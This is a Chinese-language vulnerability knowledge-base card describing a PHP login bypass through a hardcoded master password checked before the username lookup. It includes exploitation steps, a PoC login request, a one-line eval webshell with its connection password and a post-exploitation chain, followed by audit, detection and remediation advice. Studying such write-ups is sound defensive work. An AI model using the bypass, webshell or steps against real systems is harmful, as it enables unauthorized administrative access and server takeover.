---
id: web-generic-auth-php-login-hardcoded-master-password-branch
title: PHP 登录硬编码万能口令分支：password 等于固定串即复制成功登录逻辑，任意用户名（含 admin）可登录
type: scenario
domain: web
path: web/generic/auth
technique: php-login-hardcoded-master-password-branch
tags:
- php
- auth
- login-bypass
- hardcoded-credential
- logic-flaw
- code-audit
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V893
  verified_at: '2026-11-17T06:40:45+08:00'
  notes: 已对照 content.md 与14张图核对：图06/07 login.php::$DATA 返回源码，红框 if($password == "dandain12345") 分支体（session 写入 userName/system/roleId + fetchMainMenu/fetchSubMenu/modifyXML/echo 0）与下方正常成功分支完全一致，且位于 count($userInfo)==0 用户名存在性判断之前；图08/10 任意用户名/错误密码提示'用户名不存在！/密码不正确！'，图09 test+dandain12345 显示'欢迎您！[test]！'，图11 admin+dandain12345 显示'欢迎您，[admin]！'，图12-14 蚁剑连接 /data/res.php 密码 ice、文件管理 D 盘、ipconfig（Windows Server 2008 R2，ashelp），均与卡一致。与 ICPAS administrator/800823、dotnet 硬编码口令、pass=skip、手机号任意密码等既有验证卡机制不同，判重成立。原文未给产品名/版本，未设 affected_versions。未验证点：上传点位置原文未说明，未复跑。
url: /docs/web/generic/auth/web-generic-auth-php-login-hardcoded-master-password-branch/
draft: false
kb_aliases:
- 万能密码 dandain12345
- 登录逻辑缺陷
- 硬编码主口令
- 任意用户名登录
- 安全设备登录绕过
---

## 一句话结论

登录脚本里存在一个与正常成功分支代码完全相同的旁路：`if($password == "dandain12345")` 时直接 `session_start()` 写入 `userName/system/roleId`、加载菜单并返回成功；由于该判断发生在“用户名是否存在”检查之前，任意用户名（不存在的 test、已存在的 admin）配上这个固定串都能登录，admin 还能拿到管理员菜单，进而上传一句话木马 Getshell。

## 原理

- **代码结构缺陷**：`data/login.php` 先用用户输入拼 SQL 查询 `user_info`（`select passward,roleId from user_info where name="'.$userName.'"`），随后：

  ```php
  if($password == "dandain12345") {
      @session_start();
      $_SESSION['userName']=$userName; $_SESSION['system']=$system;
      $_SESSION['roleId']=$userInfo['roleId'];
      // fetchMainMenu/fetchSubMenu/modifyXML，echo "0";
  } else {
      if(count($userInfo)==0){ echo "1"; return; }      // 用户名不存在
      if($userInfo['password']!=$password){ echo "2"; return; } // 密码不正确
      // 正常成功分支，代码与上面 if 分支完全一致
  }
  ```

  硬编码判断在用户名存在性检查之前，且分支体复制了正常登录成功逻辑——典型的“调试/后门代码遗留在生产环境”的逻辑缺陷。
- **为什么任意用户名都行**：不存在的用户名使 `$userInfo` 为空，但代码仍会建立会话（`roleId` 为空/空菜单，页面仍显示已登录）；存在的 admin 则带入真实 `roleId`，得到管理员权限。密码正确性检查被固定串分支短路。
- **为什么难发现**：登录页、报错文案与正常系统一致，密码错误/用户名不存在提示都正常返回；只有试到固定串或做源码审计才会暴露。设备在 Windows 上以 IIS 承载 PHP，源码又是通过 IIS `::$DATA` 泄露才被审计到（见关联卡）。

## 触发条件

- 目标登录脚本包含类似的“密码等于固定串即走成功分支”的旁路代码，且该判断先于用户名校验/权限判定。
- 攻击者能访问登录页面（无需任何账号）；固定串可从源码泄露、固件解包、弱口令库或供应链资料获得。
- 系统未对登录接口做额外 MFA/设备绑定/频率限制。

## 利用步骤

1. 打开登录页，输入任意不存在用户名 + 任意密码，确认返回“用户名不存在！”（说明查询路径正常）。
2. 同一用户名，密码改为固定串（本例 `dandain12345`），提交后页面显示“欢迎您！[test]！”，证明逻辑旁路可用。
3. 用户名改用 `admin`，密码仍为固定串，登录后页面显示“欢迎您，[admin]！”并出现管理员菜单。
4. 在管理员功能中寻找上传点，上传一句话木马（本例 `res.php`，连接密码 ice），用蚁剑/菜刀连接。
5. 命令执行（`ipconfig` 等）确认权限（本例 Windows Server 2008 R2，Web 进程账户 ashelp）。

## PoC

```http
POST /data/login.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

userName=test&password=dandain12345&system=通用系统
```

```text
响应 0（成功），服务端建立会话：
$_SESSION['userName']=test; $_SESSION['system']=通用系统; $_SESSION['roleId']=$userInfo['roleId']
用户名换 admin 再提交同一密码 → 管理员会话
```

```text
# 后续利用（原文未给出具体上传点细节）
上传 res.php（<?php @eval($_POST['ice']);?>）→ 蚁剑连接 http://target/data/res.php 密码 ice → 命令执行
```

## 变体与关联

- 变体：固定串换成厂商默认口令/初始口令、邮箱/手机号验证码分支、`==` 松散比较（如 `0e` 类魔法哈希）等；核心是审计时对比“成功登录分支”是否被复制到了密码校验之前。
- 变体：同一登录代码里 `userName` 直接拼 SQL 还存在注入（本文未利用），可 UNION/布尔注入读取管理员口令哈希。
- 关联：[[web-dotnet-iis-ads-data-stream-source-disclosure]]（本文正是通过 IIS `::$DATA` 读取 login.php 源码才发现该逻辑缺陷）；[[web-generic-auth-dotnet-login-hardcoded-password-any-user]]（另一栈的硬编码口令登录）、[[web-generic-auth-admin-backdoor-password-skip]]（pass=skip 后门口令）、[[web-generic-auth-login-phone-any-password]]（只校验账号不校验密码）。
- 边界：固定串只在特定版本/特定部署存在；启用 MFA、IP 白名单、验证码服务端强校验时利用受限；管理入口被前置代理隔离时需先突破边界。

## 检测与防御

- **代码审计**：全局搜索登录相关文件中的 `== "`、`== '` 与密码变量比较、`$_POST['password']`；检查每个 `if` 成功分支是否复制了正常登录逻辑且位于用户名/口令校验之前；检查 `echo "0"/"1"/"2"` 之类的分支编号是否暴露逻辑结构。
- **检测信号**：同一账号大量失败后用一个固定密码成功；不存在用户名的登录却返回成功；登录成功后立刻出现上传/命令执行类请求；源码泄露事件（`::$DATA`、目录遍历）应作为前置告警。
- **防御**：删除硬编码凭据分支，登录只保留一条“查库 + 口令哈希校验（password_verify）”路径；用户名查询参数化；对登录失败做统一提示与频率限制；定期做源码与固件审计，清理调试后门。
